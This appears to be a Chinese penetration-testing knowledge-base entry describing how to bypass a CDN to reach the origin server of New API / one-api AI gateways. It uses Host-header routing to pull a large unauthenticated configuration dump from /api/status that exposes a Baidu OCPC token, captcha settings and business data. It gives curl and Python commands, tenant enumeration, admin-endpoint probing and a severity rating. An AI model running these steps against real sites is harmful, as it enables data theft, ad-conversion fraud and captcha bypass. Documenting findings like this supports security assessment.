# 前置
- 目标为 New API / one-api 系 AI 网关（多为定制构建，`/api/rankings`、`/api/perf-metrics/*`、`/api/authz/catalog` 这类官方路由可能 404 → 说明非官方 tag，别照搬公开 Nday）。
- 对外域名常挂在 CDN 后面，CDN 边缘不会回全量配置；必须先找到真实源站 IP。
- 全程 `curl -sS -k -4 --noproxy '*'` 直连（平台 mitm 代理对该段常不可用；走代理会 TLS 失败或改写响应 = 最常见假阴性）。
- 请求**必须带 `Host: <对外域名>`**：多租户网关按 Host 解析租户，Host 缺失/错误会落到默认租户或回「站点不存在」。
- 零账号、零 Cookie、零 Token、零 API Key。

# 0) 定位并确认源站
getent ahostsv4 ai.<domain>                    # 期望 CNAME → 中间域 → A 记录为源站 IP（非 Cloudflare 段）
openssl s_client -connect <ORIGIN_IP>:443 -servername ai.<domain> </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -dates
# 判据：证书 CN/SAN 只含对外域名，IP 不属于 CDN 段

# 1) 主判据：零鉴权读全量 status
curl -sS -k -4 --noproxy '*' -H 'Host: <对外域名>' https://<ORIGIN_IP>/api/status \
  -o api_status.json -w 'HTTP=%{http_code} SIZE=%{size_download}\n'

python3 - <<'PY'
import json
d = json.load(open('api_status.json'))['data']
print('top-level keys =', len(d))
for k in ('system_name','version','setup','baidu_ocpc_token','customer_support_email',
          'docs_link','server_status_url','captcha_type','price','quota_per_unit'):
    v = d.get(k)
    print(k, '=', (str(v)[:160] if v is not None else None))
print('announcements =', len(d.get('announcements') or []))
PY
# 实测期望：HTTP 200，体积数百 KB（本族实例 29543B ~ 446504B），data 顶层 118~139 键

# 判据（三条同时成立）
1) 200 + JSON `data` 对象，顶层键数量级 ≥ 数十（不是裁剪后的公开页配置）；
2) 含 baidu_ocpc_token / system_name / version / setup / customer_support_email / docs_link /
   server_status_url / pay_methods / announcements / disclaimer 等运营字段；
3) baidu_ocpc_token 连续 3 次拉取逐字节相同（排除随机占位），且敏感键递归扫描
   （secret|api_key|token|passw|dsn|conn|smtp|mch|private|stripe|license）除它之外零命中
   → 有密钥泄露但无 DB DSN/SMTP 口令/支付商户密钥，据此定 medium 而不是 high。

# 2) 证明是结构性配置问题（同源多租户）
同一 ORIGIN_IP 换 Host 头打同接口，兄弟域名取自同 CNAME 链 / 证书 SAN / 页面互链 / 官网互挂：
for h in <sib1> <sib2> <sib3>; do
  curl -sS -k --noproxy '*' -H "Host: $h" https://<ORIGIN_IP>/api/status \
    -o "st_$h.json" -w "%{http_code} %{size_download} <- $h\n"
done
# 实测：4 租户 6 vhost 全部 200，system_name / 体积 / version 各不相同
# （本族：118 键 446504B / 120 键 439868B / 138 键 83276B / 139 键 29543B）
# 额外注意明文端口：http://<ORIGIN_IP>:5000/api/status 不带 Host 也可能 200 直接回某租户

# 3) 归属对照（证明是真实源站而非 CDN 边缘）
curl -sS -k --noproxy '*' -H 'Host: <对外域名>' https://<ORIGIN_IP>/ -o home.html -w '%{http_code} %{size_download}\n'
grep -o '<title>[^<]*</title>\|canonical[^>]*' home.html
# 期望 title/canonical 与对外域名一致；裸 IP（不带 Host）是另一套 canonical/title
curl -sS -k --noproxy '*' -H 'Host: <不存在的域名>' https://<ORIGIN_IP>/api/status
# 期望 200/55~66B {"message":"站点不存在: <host>","success":false} → 租户解析完全由 Host 头决定
# 批量差分打法（最省事的归属证明）：把主站/下单站/www/裸 IP/localhost/文档站/状态站等 20+ 个候选
# Host 逐个打一遍，命中真实租户的几个 200 大体积，其余全部回「站点不存在」→ 该机是源站，且只托管
# 网关租户，主站业务后端不在本机（本族 22 个 Host：6 命中 / 16 站点不存在 / 1 个 502）

# 4) 边界（定级必做，别把 info-expose 说成后台沦陷）
for p in /api/channel/ /api/option/ /api/token/ /api/user/ /api/redemption/ /api/log/ \
         /api/user/self /api/models /v1/models; do
  curl -sS -k --noproxy '*' -H "Host: <对外域名>" "https://<ORIGIN_IP>$p" \
    -o /dev/null -w "%{http_code} %{size_download} $p\n"
done
# 实测：全部 401 / 88B → 管理面鉴权完整，未取得会话、DB 访问或兑换凭证

# 5) 泄露字段清单（据实记录，供定级与横向画像）
- 密钥类：baidu_ocpc_token（百度 OCPC 转化跟踪回传密钥，明文；跨 vhost 逐字节相同 = 真实值）
- 风控组件：aliyun_captcha_scene_id / aliyun_captcha_prefix / aliyun_captcha_region、
  tencent_captcha_app_id、captcha_type（slide-basic / aliyun）、turnstile_check
- 营销/CRM：ga4_measurement_id、uet_tag_id、salesmartly_custom_field_ids（登录名/显示名/分组/
  余额/已用/角色/域名/用户备注 的字段 ID 全映射）、oauth_allowed_origins
- 运营面：system_name、version（精确构建号，可据此筛 Nday）、setup、server_address、
  customer_support_email、docs_link、server_status_url、pay_methods、enable_stripe_topup、
  stripe_product_price、price、quota_per_unit、usd_exchange_rate、redemption_fee_rate、
  transfer_fee_rate、withdraw_max_quota、bulk_topup_discounts、announcements（数百条）、disclaimer

# 失败常见原因
- 走平台 mitm 代理 / 本机代理 → TLS 握手失败（000）或响应被改写（502、体积不符）；必须 `--noproxy '*'`。
- 不带 Host 或带错 Host → 命中默认租户或「站点不存在」，看起来像一堆无关数据；先做第 3 步归属对照。
- 只测 CDN 域名 → 只能看到边缘裁剪后的公开字段，拿不到全量；本条前提就是直连源站。
- 目标已把 /api/status 收进鉴权/白名单 → 401/404；此时先打 /api/user/groups、/api/rankings、
  /api/perf-metrics/summary 等其它匿名面做指纹与正控，别直接下「无泄露」结论。
- token 每次不同 → 随机占位，不能主张密钥泄露，降级记为「配置泄露」。
- 只有 `data` 几十字节 → 打到了 CDN 边缘或默认租户，回头做 0/3 步。
- 源站不经平台代理 → traffic_search 对该 IP 无流量可绑，别因此认为「没打通」，以落盘原始回显为准。

# 影响与边界
baidu_ocpc_token 为百度 OCPC 转化回传密钥：持有者可向广告平台伪造该账户的转化回传，
污染投放优化模型并造成推广费用浪费。阿里云验证码 scene_id/prefix + 腾讯防水墙 appid 泄露
使第三方风控接入配置透明化（可直接对照做验证码自动化）；客服邮箱、文档/状态页域名、
精确构建号 + 数百条公告/服务条款构成对运营主体的低成本完整画像。
已实测边界：管理面 /api/channel /api/option /api/token /api/user /api/redemption /api/log
/api/user/self /api/models /v1/models 全部 401；全量 JSON 正则扫描无 DB DSN / SMTP 口令 /
支付商户密钥 / 渠道上游密钥；无任何会话或兑换凭证 ⇒ info-leak / medium。
单源站多租户意味着修一个 vhost 不等于修好：必须 4 租户同步收口 /api/status 的敏感字段。

# 查重说明 / 与既有条目差异
kb#500 的 New API 段是「边缘 Host 白名单内第三方 vhost 未隔离」（New API 2.0.4、3.5KB、仅 api_info
暴露直连源站）；kb#1218 只讲 /api/status 的 start_time 进程存活判定。本条是自建真实源站 +
数百 KB / 100+ 键全量运营配置 + 第三方 OCPC 明文密钥 + 同源多租户 Host 路由 + 管理面 401 边界，
利用点与判据均不同，故单列。